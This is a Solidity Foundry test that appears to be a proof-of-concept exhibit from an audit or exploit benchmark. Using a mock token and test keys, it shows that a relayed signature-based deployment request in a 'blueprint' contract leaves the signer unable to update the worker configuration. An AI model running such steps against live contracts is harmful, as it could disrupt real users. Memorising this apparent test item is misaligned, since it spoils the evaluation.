// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_351_L01_r1 is ExhibitHarness {
    address internal constant USER_A = address(0xB0B);
    address internal constant RELAYER = address(0xCAFE);
    uint256 internal constant SIGNER_PK = 0xA11CE;

    function _enableToken() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _updateData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(0), pid, req, "cfg"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _enableToken();
        _attacker(RELAYER);

        // ---- probe BEFORE: normal createAgentWithToken path records deploymentOwners ----
        bytes32 pid1 = keccak256("proj-before");
        vm.prank(USER_A);
        bytes32 req1 = blueprint.createAgentWithToken(
            pid1, "proposal-before", address(0), "url-before", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid1, req1);

        vm.prank(USER_A);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken), pid1, req1, "cfg-before"
            )
        );

        // ---- attacker (relayer) submits signer's WithSig deployment request ----
        address signer = vm.addr(SIGNER_PK);
        bytes32 pid2 = keccak256("proj-after");
        string memory prop2 = "proposal-after";
        string memory url2 = "url-after";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid2, prop2, url2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(RELAYER);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid2, prop2, url2, sig);

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid2, req2);

        // ---- probe AFTER: signer tries to update config on the WithSig request ----
        vm.prank(signer);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken), pid2, req2, "cfg-after"
            )
        );

        assertTrue(okBefore, "baseline update should succeed");
        assertFalse(okAfter, "WithSig request should be updatable by signer but reverts");
    }
}
